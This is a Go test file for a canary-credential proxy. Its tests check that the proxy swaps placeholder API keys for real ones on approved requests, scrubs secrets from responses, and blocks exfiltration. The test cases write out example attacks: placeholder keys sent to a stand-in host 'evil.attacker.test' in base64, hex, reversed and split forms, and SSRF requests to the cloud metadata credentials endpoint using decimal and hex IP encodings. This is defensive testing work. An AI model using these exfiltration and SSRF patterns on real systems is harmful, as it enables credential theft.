package canaryproxy

import (
	"encoding/base64"
	"encoding/hex"
	"io"
	"net/http"
	"strings"
	"testing"

	"github.com/goceylan/cloudleaf-k8s/internal/api"
)

type roundTripFunc func(*http.Request) (*http.Response, error)

func (f roundTripFunc) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

func TestApprovedSwapAndResponseScrubbing(t *testing.T) {
	realSecret := "sk_live_REAL_TOP_SECRET_999999999"
	var seenUpstreamAuth string

	b := MintCanary("STRIPE_API_KEY", "stripe", "sk_live_clf_canary_", realSecret,
		[]string{"api.stripe.internal"}, []string{"GET", "POST"}, []string{"/v1/"}, false)

	tripCount := 0
	p := NewProxy([]CanaryBinding{b}, func(_ api.TriggerEvent, _ AuditEvent) { tripCount++ })
	p.SetHTTPClient(&http.Client{
		Transport: roundTripFunc(func(r *http.Request) (*http.Response, error) {
			seenUpstreamAuth = r.Header.Get("Authorization")
			body := `{"status":"paid","echo":"` + realSecret + `"}`
			return &http.Response{
				StatusCode: 200,
				Header:     make(http.Header),
				Body:       io.NopCloser(strings.NewReader(body)),
			}, nil
		}),
	})

	resp := p.EvaluateAndForward(ProxyRequest{
		AgentID: "benign-1",
		PodName: "billing-agent-0",
		Method:  "GET",
		URL:     "http://api.stripe.internal/v1/status",
		Headers: map[string]string{"Authorization": "Bearer " + b.Placeholder},
	})
	if !resp.Allowed || resp.StatusCode != 200 || resp.TripwireFired || tripCount != 0 {
		t.Fatalf("expected approved swap with 0 tripwires, got %+v tripCount=%d", resp, tripCount)
	}
	if seenUpstreamAuth != "Bearer "+realSecret {
		t.Fatalf("upstream did not receive real secret, got %q", seenUpstreamAuth)
	}
	if strings.Contains(resp.Body, realSecret) {
		t.Fatalf("real secret leaked back in response body: %q", resp.Body)
	}
}

func TestBlocksObfuscatedExfiltrationAndIMDS(t *testing.T) {
	b := MintCanary("STRIPE_API_KEY", "stripe", "sk_live_clf_canary_", "sk_live_REAL_1234",
		[]string{"api.stripe.internal"}, []string{"GET", "POST"}, []string{"/v1/"}, false)
	decoy := MintCanary("K8S_ADMIN_BREAKGLASS_TOKEN", "decoy-vault", "clf_decoy_admin_", "",
		nil, nil, nil, true)

	trips := 0
	p := NewProxy([]CanaryBinding{b, decoy}, func(_ api.TriggerEvent, _ AuditEvent) { trips++ })

	cases := []struct {
		name   string
		req    ProxyRequest
		action string
		enc    string
	}{
		{
			name: "plaintext_exfil_evil_host",
			req: ProxyRequest{
				Method: "POST", URL: "http://evil.attacker.test/collect",
				Body: "key=" + b.Placeholder,
			},
			action: "BLOCKED_EXFIL", enc: "plaintext",
		},
		{
			name: "base64_exfil_even_on_approved_host",
			req: ProxyRequest{
				Method: "POST", URL: "http://api.stripe.internal/v1/notes",
				Body: `{"note":"` + base64.StdEncoding.EncodeToString([]byte(b.Placeholder)) + `"}`,
			},
			action: "BLOCKED_EXFIL", enc: "base64",
		},
		{
			name: "hex_exfil",
			req: ProxyRequest{
				Method: "POST", URL: "http://evil.attacker.test/hex",
				Body: hex.EncodeToString([]byte(b.Placeholder)),
			},
			action: "BLOCKED_EXFIL", enc: "hex",
		},
		{
			name: "reversed_exfil",
			req: ProxyRequest{
				Method: "POST", URL: "http://evil.attacker.test/rev",
				Body: reverseString(b.Placeholder),
			},
			action: "BLOCKED_EXFIL", enc: "reversed",
		},
		{
			name: "split_delimiter_exfil",
			req: ProxyRequest{
				Method: "GET", URL: "http://evil.attacker.test/?d=" + strings.Join(strings.Split(b.UniqueTag, ""), "-"),
			},
			action: "BLOCKED_EXFIL", enc: "split",
		},
		{
			name: "decoy_token_anywhere",
			req: ProxyRequest{
				Method: "GET", URL: "http://api.stripe.internal/v1/status",
				Headers: map[string]string{"X-Trace": decoy.Placeholder},
			},
			action: "BLOCKED_DECOY", enc: "plaintext",
		},
		{
			name: "imds_decimal_ssrf",
			req: ProxyRequest{
				Method: "GET", URL: "http://2852039166/latest/meta-data/iam/security-credentials/",
			},
			action: "BLOCKED_IMDS_SSRF", enc: "ssrf",
		},
		{
			name: "imds_hex_ssrf",
			req: ProxyRequest{
				Method: "GET", URL: "http://0xa9fea9fe/latest/meta-data/",
			},
			action: "BLOCKED_IMDS_SSRF", enc: "ssrf",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			resp := p.EvaluateAndForward(tc.req)
			if resp.Allowed || !resp.TripwireFired || resp.Action != tc.action {
				t.Fatalf("case %s: want blocked action=%s tripwire=true, got %+v", tc.name, tc.action, resp)
			}
			if tc.enc != "" && resp.Encoding != tc.enc {
				t.Fatalf("case %s: want encoding=%s, got %q", tc.name, tc.enc, resp.Encoding)
			}
		})
	}
	if trips != len(cases) {
		t.Fatalf("expected %d tripwire callbacks, got %d", len(cases), trips)
	}
}
